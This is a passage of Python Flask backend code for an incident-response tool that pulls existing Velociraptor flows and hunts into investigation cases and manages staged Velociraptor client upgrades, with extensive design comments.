    denied = set() if case_access.sees_all(me) else case_access.denied_orgs(me["username"])
    out = [{"id": o["id"], "name": "root" if o["id"] == "root" else (o.get("name") or o["id"])}
           for o in orgs if o.get("id") and o["id"] not in denied]
    out.sort(key=lambda o: (o["id"] != "root", o["name"].lower()))
    return jsonify({"orgs": out or [{"id": "root", "name": "root"}], "current": velo_org.current() or "root"})


# ============================================================================
# Artifact Definitions
# ============================================================================

# Cache for artifact definitions (refreshed every 5 minutes)
_artifact_cache = {"data": None, "timestamp": 0}
_ARTIFACT_CACHE_TTL = 300  # 5 minutes


@velociraptor_bp.route('/api/velociraptor/artifacts', methods=['GET'])
def get_artifacts():
    """Get all available artifact definitions from Velociraptor.

    Returns cached data if available and fresh (< 5 min old).
    Use ?refresh=true to force refresh.
    """
    import time

    force_refresh = request.args.get('refresh', '').lower() == 'true'
    current_time = time.time()

    # Return cached data if fresh
    if not force_refresh and _artifact_cache["data"] and (current_time - _artifact_cache["timestamp"]) < _ARTIFACT_CACHE_TTL:
        return jsonify({
            "artifacts": _artifact_cache["data"],
            "cached": True,
            "count": len(_artifact_cache["data"])
        })

    # Fetch fresh data
    artifacts = get_artifact_definitions()

    if artifacts is None:
        # Return cached data if available, even if stale
        if _artifact_cache["data"]:
            return jsonify({
                "artifacts": _artifact_cache["data"],
                "cached": True,
                "stale": True,
                "count": len(_artifact_cache["data"]),
                "error": "Could not refresh - using stale cache"
            })
        return jsonify({"error": "Failed to connect to Velociraptor"}), 500

    # Update cache
    _artifact_cache["data"] = artifacts
    _artifact_cache["timestamp"] = current_time

    return jsonify({
        "artifacts": artifacts,
        "cached": False,
        "count": len(artifacts)
    })


# =============================================================================
# Adopt an existing Velociraptor flow / hunt into the active case
# =============================================================================
#
# Closes the loop the product was missing: investigators work in parallel in the
# Velociraptor GUI, and until now nothing they collected there could ever reach
# an Intact case — a case could only contain runs Intact itself dispatched (or an
# offline-collector ZIP). So the case froze as a snapshot of the automated pass
# while the real investigation walked away from it.
#
# This is deliberately NOT a second launch path. It starts no collection and
# touches no endpoint: it reads results the Velociraptor server ALREADY holds for
# an id the operator types, through the exact same fetch fusion uses
# (get_existing_collection_results), filtered to SUPPORTED_ARTIFACTS at the
# boundary so no unmapped raw Velociraptor data enters the graph.

_ADOPT_ID_HINT = ("Expected a Velociraptor flow id (F.XXXXXXXX), "
                  "a hunt id (H.XXXXXXXX), a hunt-derived flow id (F.XXXXXXXX.H), "
                  "or a workflow id from the Workflows page "
                  "(velociraptor_collection_1789045831972).")


def _adopt_normalize_id(value):
    """('hunt'|'flow', canonical_id) for a well-formed id, else (None, None).

    A hunt-derived flow id (F.xxx.H) IS a hunt: get_existing_collection_results
    normalizes it to H.xxx before querying hunt_flows(), so classify it as one
    here too — otherwise it would take the single-flow path and find nothing.
    """
    from services.agentic.collectors._base import _is_valid_hunt_or_derived_flow_id
    from services.vql_safety import is_valid_flow_id

    v = (value or "").strip()
    if not v:
        return None, None
    if _is_valid_hunt_or_derived_flow_id(v):
        return "hunt", v
    if is_valid_flow_id(v):
        return "flow", v
    return None, None


def _adopt_ids_in_details(details):
    """Every Velociraptor locator a run row names, lowercased for comparison.

    Covers the four shapes runs actually store: `flow_id` (a LIST when several
    clients were selected, a bare string when one was), `hunt_id`, and the
    `offline_*` pair an offline-collector import stamps.
    """
    out = set()
    for key in ("flow_id", "hunt_id", "offline_flow_id", "offline_hunt_id"):
        val = (details or {}).get(key)
        if isinstance(val, list):
            out.update(str(v).strip().lower() for v in val if v)
        elif val:
            out.add(str(val).strip().lower())
    return out



def _is_workflow_run_id(value):
    """True for an Intact workflow id as the Workflows page shows it:
    `velociraptor_collection_1789045831972`, `aws_offline_2f5615076aea`.

    Checked before the id reaches storage. It can never be mistaken for a
    Velociraptor id: those always contain a dot, workflow ids never do."""
    import re
    return bool(re.fullmatch(r"[a-z][a-z0-9_]{0,60}_[0-9a-z]{6,40}", (value or "").strip()))


def _adopt_locators_of_run(run):
    """What a stored Intact run can hand to Add by ID: (reason, ids).

    Every Velociraptor run type records its locators in `details`:
      velociraptor_collection  flow_id -- a list when several clients were picked
      velociraptor_hunt        hunt_id -- whole hunts and per-artifact hunt rows
      velociraptor_upload      offline_hunt_id / offline_flow_id -- the offline
                               collector ZIP is imported INTO Velociraptor, which is
                               what minted those ids, so its rows are on the server
      velociraptor_adopt       flow_id or hunt_id
    A hunt wins over its flows: adopting the hunt already pulls every client.

    reason is None when there is something to pull, otherwise:
      'collector' -- the run BUILT an offline collector binary; it holds no data,
                     which comes back later as an upload with its own workflow id;
      'none'      -- the run collected nothing from Velociraptor."""
    run = run or {}
    details = run.get("details") or {}
    if run.get("automation_type") == "velociraptor_offline_collector":
        return "collector", []

    def as_list(v):
        if isinstance(v, list):
            return [x for x in v if x]
        return [v] if v else []

    hunts = as_list(details.get("hunt_id")) + as_list(details.get("offline_hunt_id"))
    ids = hunts or (as_list(details.get("flow_id")) + as_list(details.get("offline_flow_id")))
    out = []
    for i in ids:
        i = str(i).strip()
        if i and i not in out:
            out.append(i)
    return (None, out) if out else ("none", [])


def _adopt_from_workflow(source_run_id):
    """Add by ID with an Intact workflow id: pull the Velociraptor flows or hunt
    that run collected into the ACTIVE case, as new adopt runs.

    Nothing is copied out of the source run and it is never re-tagged -- a run
    belongs to one case. The rows are read from Velociraptor again, exactly as
    adopting the flow id by hand would, so both cases hold their own copy and
    neither can change the other's evidence."""
    import threading
    from services.file_storage_service import get_workflow
    from services.workflow_service import _resolve_case_id

    case_id = _resolve_case_id("velociraptor_adopt", None)
    if not case_id:
        return jsonify({"error": "No active case to adopt into."}), 400

    source = get_workflow(source_run_id)
    from flask import session
    from services import case_access
    if source and not case_access.run_visible(source, case_access.caller_row(session)):
        source = None       # a restricted case's run: "no such workflow", like any other
    if not source:
        return jsonify({"error": f"No workflow with id {source_run_id}. "
                                 f"Copy it from the Workflows page."}), 404
    if source.get("case_id") == case_id:
        return jsonify({"error": f"{source_run_id} is already part of this case.",
                        "duplicate": True, "run_id": source_run_id}), 409

    reason, locators = _adopt_locators_of_run(source)
    if reason == "collector":
        return jsonify({"error": f"{source_run_id} built an offline collector and holds no "
                                 f"data. Its results come back as an upload -- use that "
                                 f"upload's workflow id instead."}), 400
    if reason == "none":
        return jsonify({"error": f"{source_run_id} is a "
                                 f"{source.get('automation_type') or 'non-Velociraptor'} run "
                                 f"with no Velociraptor collection to pull."}), 400

    # Its ids live in the org the source ran in: the adopt runs (and their
    # threads) are created in it, whatever org this browser has selected. The
    # next request sets its own org again (app.py), so this does not leak.
    from services import velo_org
    velo_org.set_current(velo_org.of_run(source))

    started, skipped = [], []
    for raw in locators:
        # Same order as a typed id: validate, then refuse a duplicate, then create.
        kind, ident = _adopt_normalize_id(raw)
        if not kind:
            continue
        existing = _adopt_existing_run(case_id, ident)
        if existing:
            skipped.append({"id": ident, "run_id": existing.get("run_id")})
            continue
        run_id = create_automation_run(
            automation_type="velociraptor_adopt",
            name=f"Adopt {'hunt' if kind == 'hunt' else 'flow'} {ident} from {source_run_id}",
            details={("hunt_id" if kind == "hunt" else "flow_id"): ident,
                     "adopted_id": ident,
                     "adopted_from_run": source_run_id,
                     "is_agentic": False},
            case_id=case_id,
        )
        add_log_to_run(run_id, f"Adopting {kind} {ident} from workflow {source_run_id} into the case")
        threading.Thread(target=_adopt_worker, args=(run_id, kind, ident), daemon=True).start()
        started.append({"run_id": run_id, "kind": kind, "id": ident})

    if not started:
        if skipped:
            return jsonify({"error": f"Everything {source_run_id} collected is already in this case.",
                            "duplicate": True, "skipped": skipped}), 409
        return jsonify({"error": f"{source_run_id} names no valid Velociraptor id."}), 400
    return jsonify({"from_run": source_run_id, "runs": started, "skipped": skipped}), 202

# A run in one of these states holds no data for its id — it either never
# fetched any or was stopped before it could. Blocking a re-adopt on one strands
# the operator: Velociraptor was briefly unreachable, the adopt failed, and the
# id can now never be adopted into this case again.
_ADOPT_DEAD_STATUSES = ("failed", "cancelled", "error", "stopped")


def _adopt_existing_run(case_id, ident):
    """The run already holding `ident` IN THIS CASE, or None.

    Scoped to the case on purpose: the operator asked for "an id that doesn't
    exist in this specific case". The same flow legitimately belongs to two
    cases when one incident spans them, so this is a duplicate check, not an
    ownership claim.

    A failed or cancelled attempt does NOT count. It contributed nothing, so
    treating it as a duplicate would turn one transient Velociraptor outage into
    a permanent refusal, with a 409 pointing at a run that has no data to fetch.
    """
    from services.workflow_service import get_automation_runs_by_case
    needle = {ident.strip().lower()}
    # F.xxx.H and H.xxx are the same hunt wearing two names — compare both.
    if ident.startswith("F.") and ident.endswith(".H"):
        needle.add(("H." + ident[2:-2]).lower())
    elif ident.startswith("H."):
        needle.add(("F." + ident[2:] + ".H").lower())
    for run in (get_automation_runs_by_case(case_id) or []):
        if (run.get("status") or "").lower() in _ADOPT_DEAD_STATUSES:
            continue
        if _adopt_ids_in_details(run.get("details")) & needle:
            return run
    return None


def _adopt_not_found_message(ident):
    # It is looked up in ONE org -- the one selected when Add by ID was
    # clicked -- so a right id in another org reads exactly like a typo.
    try:
        from services import velo_org
        org = velo_org.current() or "root"
    except ImportError:
        org = "root"
    return (f"{ident} was not found on the Velociraptor server in org {org}. "
            f"If it was collected in another org, add it from a case in that org "
            f"(the org is set on the case). Otherwise check the id: a flow looks like "
            f"F.XXXXXXXX, a hunt like H.XXXXXXXX, and a hunt's per-client "
            f"flow like F.XXXXXXXX.H.")


def _adopt_id_exists(kind, ident):
    """True/False once Velociraptor answered whether it holds `ident`; None when
    it could not be asked (down, slow) -- the run is then created as before and
    its worker reports the outcome, so a lookup blip never refuses a real id.

    The same lookups the worker makes, minus the reads: hunts() for a hunt (a
    hunt-derived F.xxx.H as H.xxx), and the flow on any client for a flow -- and
    for F.xxx.H too, which an offline-collector import also produces."""
    queries = []
    if kind == "hunt":
        hid = "H." + ident[2:-2] if ident.startswith("F.") else ident
        queries.append(f"SELECT hunt_id FROM hunts() WHERE hunt_id = '{hid}' LIMIT 1")
    if ident.startswith("F."):
        queries.append("SELECT * FROM foreach(row={SELECT client_id AS C FROM clients()}, "
                       f"query={{SELECT C FROM flows(client_id=C, flow_id='{ident}')}}) LIMIT 1")
    channel = None
    try:
        channel = setup_velociraptor_connection()
        if not channel:
            return None
        stub = api_pb2_grpc.APIStub(channel)
        for vql in queries:
            req = api_pb2.VQLCollectorArgs(max_wait=10, max_row=1,
                                           Query=[api_pb2.VQLRequest(VQL=vql)])
            for resp in stub.Query(req, timeout=30):
                if resp.Response and json.loads(resp.Response):
                    return True
        return False
    except Exception as e:  # noqa: BLE001
        print(f"[ADOPT] existence check for {ident} failed: {e}", flush=True)
        return None
    finally:
        if channel:
            try:
                channel.close()
            except Exception:  # noqa: BLE001
                pass


def _adopt_worker(run_id, kind, ident):
    """Read the flow/hunt's supported rows and persist them where fusion looks.

    Owns the run's terminal state on EVERY path, including the empty ones — a
    run left at 'running' is a row the operator can never clear, and one marked
    'completed' with nothing in it is worse: the fuse would count it as a member
    that contributed zero and never look at it again.
    """
    from services.agentic.collectors import (
        get_existing_collection_results, persist_pipeline_artifacts)
    from services.fusion.mappers.agentic import SUPPORTED_ARTIFACTS
    from services.workflow_service import mutate_run_details

    empty_reads = []
    try:
        update_run_status(run_id, "running", progress=5)
        add_log_to_run(run_id, f"=== Adopting Velociraptor {kind} {ident} ===")
        add_log_to_run(run_id, "Reading results the Velociraptor server already "
                               "holds. No collection is started and no endpoint "
                               "is contacted.")
        add_log_to_run(run_id, f"Artifact filter: fusion's supported set "
                               f"({len(SUPPORTED_ARTIFACTS)} artifacts). Anything "
                               f"else in this collection is skipped.")
        update_run_status(run_id, "running", progress=10)

        # Checked BEFORE the read, exactly as the fuse does: a hunt that can gain
        # nothing (stopped or expired, every client done) makes this copy whole, so
        # it is marked settled below. Without the mark the auto-fuse this adopt
        # arms re-read the whole hunt seconds later -- 188,790 rows again, logged
        # into this already COMPLETED run and rewriting the snapshot just saved
        # (QA 2026-11-08, H.D8RUHI8ARBOH8). A FLOW's client is only known after the
        # read, so no mark there: the fuse re-reads it once and marks it itself.
        from services.fusion import store as fusion_store
        settled = fusion_store._hunt_final(ident) if kind == "hunt" else None
        if kind == "hunt":
            results, artifacts, client_info = get_existing_collection_results(
                run_id, hunt_id=ident,
                only_artifacts=SUPPORTED_ARTIFACTS, progress_log=True)
        else:
            # No client scoping: the fetch enumerates every client and locates
            # the flow itself, so asking the operator which host it came from
            # bought nothing but a field to get wrong.
            results, artifacts, client_info = get_existing_collection_results(
                run_id, flow_id=ident,
                only_artifacts=SUPPORTED_ARTIFACTS, progress_log=True,
                empty_reads=empty_reads)

        update_run_status(run_id, "running", progress=85)
        total = sum(len(rows) for rows in (results or {}).values())
        if total == 0:
            # THREE different failures wear the same zero, and telling them
            # apart decides where the operator goes looking. `client_info` is populated
            # only once the collection has actually been LOCATED on a client, so
            # empty means the id isn't on this server at all — a typo — while
            # populated means it is there and simply carries nothing fusion maps.
            # Reporting "no supported artifacts" for a mistyped id sends someone
            # to argue about the allowlist over a transposed character.
            if not client_info:
                msg = _adopt_not_found_message(ident)
            else:
                where = ", ".join(sorted(
                    ((info or {}).get("hostname") or cid)
                    for cid, info in client_info.items())) or "the server"
            if client_info and empty_reads:
                # The third: the allowlist admitted
                # sources and every one of them read 0 rows. F.DB1MDRE9ATTNA was
                # such a flow -- really empty -- and the run blamed the allowlist.
                # A read the server refused looks the same from here, except it
                # carries VQL log lines, so they are quoted when present.
                said = [ln for _, lines in empty_reads for ln in lines]
                msg = (f"{ident} was found on {where} with {len(empty_reads)} "
                       f"supported artifact source(s), but every one returned 0 "
                       f"rows — the collection holds nothing to add to the case.")
                if said:
                    msg += (f" Velociraptor also logged: "
                            f"{' | '.join(dict.fromkeys(said))}")
            elif client_info:
                msg = (f"{ident} was found on {where}, but none of its artifacts "
                       f"are ones fusion maps — nothing was added to the case. "
                       f"The log above lists what it collected and what was "
                       f"skipped.")
            add_log_to_run(run_id, msg, "error")
            update_run_status(run_id, "failed", error=msg)
            return

        hostnames = {str(cid): (info or {}).get("hostname")
                     for cid, info in (client_info or {}).items()
                     if cid and (info or {}).get("hostname")}

        def _stamp(det):
            det["hostnames"] = {**(det.get("hostnames") or {}), **hostnames}
            det["artifacts"] = sorted(artifacts or [])
            det["total_rows"] = total
            # A FLOW locator must carry its client_id: at fuse time
            # _velo_hunt_contribution re-pulls live and needs flow_id AND
            # client_id together. Nobody supplies it, so persist whichever client
            # the fetch resolved the flow on — without this the adopted flow
            # fuses once and can never be re-read.
            if kind == "flow" and not det.get("client_id"):
                resolved = next(iter(client_info or {}), None)
                if resolved:
                    det["client_id"] = resolved

        mutate_run_details(run_id, _stamp)

        for cid, info in sorted((client_info or {}).items()):
            host = (info or {}).get("hostname") or "unknown host"
            add_log_to_run(run_id, f"  host {host} ({cid})")
        for name in sorted(results or {}):
            add_log_to_run(run_id, f"  {name}: {len(results[name])} row(s)")

        update_run_status(run_id, "running", progress=92)
        add_log_to_run(run_id, "Persisting rows where the case graph reads them…")
        persist_pipeline_artifacts(run_id, results)
        if settled is not None:
            fusion_store._write_final(fusion_store._raw_results_path(run_id, {}),
                                      {"settled": settled, "hostnames": hostnames})
            add_log_to_run(run_id, f"The {kind} is finished in Velociraptor, so the case "
                                   f"reads this saved copy from now on instead of "
                                   f"downloading it again.")

        add_log_to_run(
            run_id,
            f"Adopted {total} row(s) across {len(artifacts or [])} supported "
            f"artifact(s) from {len(client_info or {})} host(s) into the case.",
            "success")
        add_log_to_run(run_id, "The case graph and report refresh on their own "
                               "shortly — no need to press Fusion.")
        # No explicit fuse call: velociraptor_adopt is in AGENTIC_TYPES, so
        # update_run_status arms the debounced auto-fuse for the case.
        update_run_status(run_id, "completed", progress=100)

    except Exception as e:
        print(f"[ADOPT] {ident} failed: {e}", flush=True)
        traceback.print_exc()
        try:
            add_log_to_run(run_id, f"Adopt failed: {e}", "error")
            update_run_status(run_id, "failed", error=str(e))
        except Exception:
            pass


@velociraptor_bp.route('/api/velociraptor/adopt', methods=['POST'])
def adopt_velociraptor_collection():
    """Pull an existing Velociraptor flow/hunt into the active case by id."""
    try:
        import threading
        from services.workflow_service import _resolve_case_id

        data = request.get_json(silent=True) or {}
        raw_id = (data.get('id') or data.get('flow_id') or data.get('hunt_id') or '')

        kind, ident = _adopt_normalize_id(raw_id)
        if not kind and _is_workflow_run_id(raw_id):
            # An Intact workflow id copied from the Workflows page: pull the
            # Velociraptor collection that run made into this case.
            return _adopt_from_workflow(str(raw_id).strip())
        if not kind:
            # Validate BEFORE anything else: these ids are interpolated straight
            # into VQL downstream, and this is the first route that takes one
            # from an operator rather than from a run we created.
            return jsonify({"error": f"'{str(raw_id).strip()}' is not a valid id. "
                                     f"{_ADOPT_ID_HINT}"}), 400

        case_id = _resolve_case_id("velociraptor_adopt", None)
        if not case_id:
            return jsonify({"error": "No active case to adopt into."}), 400

        existing = _adopt_existing_run(case_id, ident)
        if existing:
            label = existing.get('name') or existing.get('run_id')
            if (existing.get("status") or "").lower() in ("pending", "running"):
                # Not "already in the case" — it is arriving right now. Telling
                # someone to press Fetch results on a run that is still fetching
                # is the wrong instruction.
                hint = (f"{ident} is being adopted right now by \"{label}\". "
                        f"Watch it in Workflows.")
            else:
                hint = (f"{ident} is already in this case as \"{label}\". "
                        f"Use Fetch results on that run to pull anything new.")
            return jsonify({
                "error": hint,
                "duplicate": True,
                "run_id": existing.get("run_id"),
            }), 409

        # A typo used to be accepted (202) and leave a failed run in the case
        # each time, the "not found" only showing in Workflows (C-043).
        if _adopt_id_exists(kind, ident) is False:
            return jsonify({"error": _adopt_not_found_message(ident)}), 404

        run_id = create_automation_run(
            automation_type="velociraptor_adopt",
            name=f"Adopt {'hunt' if kind == 'hunt' else 'flow'} {ident}",
            details={("hunt_id" if kind == "hunt" else "flow_id"): ident,
                     "adopted_id": ident,
                     # An analyst ran this by hand in the Velociraptor GUI — no
                     # agent was involved. Display label only (_run_passes_gate
                     # admits every Velociraptor run), but it should be honest.
                     "is_agentic": False},
            case_id=case_id,
        )
        add_log_to_run(run_id, f"Adopting {kind} {ident} into the case")

        threading.Thread(target=_adopt_worker,
                         args=(run_id, kind, ident),
                         daemon=True).start()

        return jsonify({"run_id": run_id, "kind": kind, "id": ident}), 202

    except Exception as e:
        print(f"[ADOPT] ✗ {e}", flush=True)
        traceback.print_exc()
        return jsonify({"error": str(e)}), 500


# --- Settings → Velociraptor: client versions (read-only; step 1 of the client upgrade) ---
@velociraptor_bp.route('/api/velociraptor/clients/versions', methods=['GET'])
def velociraptor_client_versions():
    """Summary of the whole fleet + ONE page of clients, filtered here (a fleet of
    thousands is never sent, nor rendered, whole). Filters: state, os, version,
    online (1/0), q (host or client id), reason ('eligible' or a not-upgradable
    key), hide=unknown (collapse clients that never reported a version);
    sort (host / org / os / version / upgrade / last_seen) + dir=desc; page (1-based),
    per (<= 200). Each row carries upgrade={code, text} for the table's column."""
    from services.velociraptor_clients import (client_versions, summarize, filter_clients, sort_clients,
                                               upgrade_status)
    a = request.args
    try:
        status = client_versions()
    except Exception as e:  # noqa: BLE001 -- the tab shows the reason
        return jsonify({"error": f"Could not read client versions: {e}"}), 502
    online = {"1": True, "0": False}.get(a.get("online", ""))
    rows = filter_clients(status, state=a.get("state") or None, os=a.get("os") or None,
                          version=a.get("version"), online=online, q=a.get("q"), reason=a.get("reason") or None,
                          hide_unknown=a.get("hide") == "unknown")
    rows = sort_clients(rows, a.get("sort") or "", a.get("dir") == "desc")
    per = max(1, min(200, int(a.get("per", 50) or 50)))
    pages = max(1, -(-len(rows) // per))
    page = max(1, min(pages, int(a.get("page", 1) or 1)))
    shown = [{**c, "upgrade": dict(zip(("code", "text"), upgrade_status(c)))}
             for c in rows[(page - 1) * per: page * per]]
    return jsonify({"summary": summarize(status), "clients": shown,
                    "filtered": len(rows), "page": page, "pages": pages, "per": per})


# The pilot box asks on every keystroke, and client_versions() is two full-fleet
# VQL queries plus classification: at 1,000 clients, typing a host name ran it
# once per letter. Ten seconds is shorter than anyone takes to pick a pilot.
_PILOT_FLEET_TTL = 10
_pilot_fleet = {"data": None, "at": 0.0}
_pilot_fleet_lock = threading.Lock()


def _pilot_fleet_status():
    from services.velociraptor_clients import client_versions
    # Held across the fetch on purpose: keystrokes that land while it runs wait
    # for that one answer instead of each starting their own fleet query.
    with _pilot_fleet_lock:
        if _pilot_fleet["data"] is None or time.time() - _pilot_fleet["at"] >= _PILOT_FLEET_TTL:
            _pilot_fleet["data"] = client_versions()
            _pilot_fleet["at"] = time.time()
        return _pilot_fleet["data"]


@velociraptor_bp.route('/api/velociraptor/clients/pilot-candidates', methods=['GET'])
def velociraptor_pilot_candidates():
    """Autocomplete for the pilot box: every client matching ?q= (at most 20), the
    ones that may pilot (online, behind, upgradable) first. The others come back
    with `why` so the box can show them greyed -- typing a host name always finds
    it, and still can't pilot the wrong client."""
    from services.velociraptor_clients import filter_clients, eligibility
    rows = []
    for c in filter_clients(_pilot_fleet_status(), q=request.args.get("q", "")):
        key, why = eligibility(c)
        if key is None and not c["online"]:
            key, why = "offline", "offline -- a pilot must be online"
        rows.append({"client_id": c["client_id"], "hostname": c["hostname"], "os": c["os"],
                     "version": c["version"], "org_name": c.get("org_name") or "root",
                     "ok": key is None, "why": why})
    rows.sort(key=lambda r: (not r["ok"], r["hostname"].lower()))
    return jsonify({"clients": rows[:20]})


@velociraptor_bp.route('/api/velociraptor/clients/refresh-info', methods=['POST'])
def velociraptor_refresh_client_info():
    """Ask every client to re-report its version (Generic.Client.Info hunt)."""
    from services.velociraptor_clients import refresh_client_info, REFRESH_HUNT_DAYS
    hunt_id = refresh_client_info()
    if not hunt_id:
        return jsonify({"error": "Velociraptor did not create the hunt (see the backend log)"}), 502
    return jsonify({"hunt_id": hunt_id, "open_days": REFRESH_HUNT_DAYS})


# --- Settings → Velociraptor: the client upgrade (package, then pilot, then the rest) ---
@velociraptor_bp.route('/api/velociraptor/clients/upgrade-state', methods=['GET'])
def velociraptor_upgrade_state():
    """The packages last built (if any), whether their pilot passed, who is eligible,
    and the upgrade being followed. (Packages are built by the upgrade run itself.)"""
    from services.velociraptor_clients import package_state, pilot_passed, client_versions
    from services.velociraptor_clients import running_upgrade
    pkg = package_state()
    run = running_upgrade()
    rd = (run or {}).get("details") or {}
    out = {"package": pkg, "pilot_passed": bool(pkg) and pilot_passed(pkg["package_id"]),
           # an upgrade still being followed (pilot 15 min, the rest 24 h): the tab says
           # "in progress -- no need to start it again, wait for it to finish"
           "running": {"run_id": run.get("run_id"), "name": run.get("name"), "stage": rd.get("stage"),
                       "started": run.get("created_at"), "watch_until": rd.get("watch_until"),
                       "total": len(rd.get("targets") or []), "upgraded": len(rd.get("upgraded") or []),
                       "failed": len(rd.get("failed") or [])} if run else None}
    try:      # counts only: a fleet of thousands is summarised, never listed here
        from services.velociraptor_clients import summarize, version_key
        status = client_versions()
        sm = summarize(status)
        out["eligible"], out["eligible_online"] = sm["eligible"], sm["eligible_online"]
        # the download window "Upgrade all" would use, sized by what each eligible
        # client downloads (the page used to estimate it from the count alone)
        from services.velociraptor_clients import OS_UPGRADE, client_package, eligibility, spread_seconds
        out["spread_seconds"] = spread_seconds(1, sum(OS_UPGRADE[client_package(c)]["mb"] for c in status["clients"]
                                                     if eligibility(c)[0] is None))
        if out["running"]:
            # live, not the run's last (hourly) check: which of its targets already report
            # the server's version -- it read "0 of 4" with 3 already upgraded
            server = version_key(status["server_version"])
            now = {c["client_id"]: c for c in status["clients"]}
            out["running"]["upgraded"] = sum(1 for t in rd.get("targets") or []
                                             if version_key((now.get(t["client_id"]) or {}).get("version")) == server)
    except Exception as e:  # noqa: BLE001 -- the tab still shows the package
        out["error"] = str(e)
    return jsonify(out)


@velociraptor_bp.route('/api/velociraptor/clients/upgrade', methods=['POST'])
def velociraptor_upgrade_clients():
    """Start the pilot (stage=pilot, optional client_ids) or a wave of the rest (stage=rest,
    optional label = a Velociraptor label, limit = at most this many clients)."""
    # One run covers the clients of every Velociraptor org, each upgraded with a
    # package carrying its own org's client config (velociraptor_clients).
    from services.velociraptor_clients import start_upgrade
    body = request.get_json(silent=True) or {}
    try:
        run_id = start_upgrade(body.get("stage"), body.get("client_ids") or None,
                               label=(body.get("label") or "").strip() or None, limit=body.get("limit") or None,
                               without_pilot=body.get("without_pilot") is True)
    except ValueError as e:
        return jsonify({"error": str(e)}), 400
    except Exception as e:  # noqa: BLE001
        return jsonify({"error": f"Could not start the upgrade: {e}"}), 502
    return jsonify({"run_id": run_id}), 202
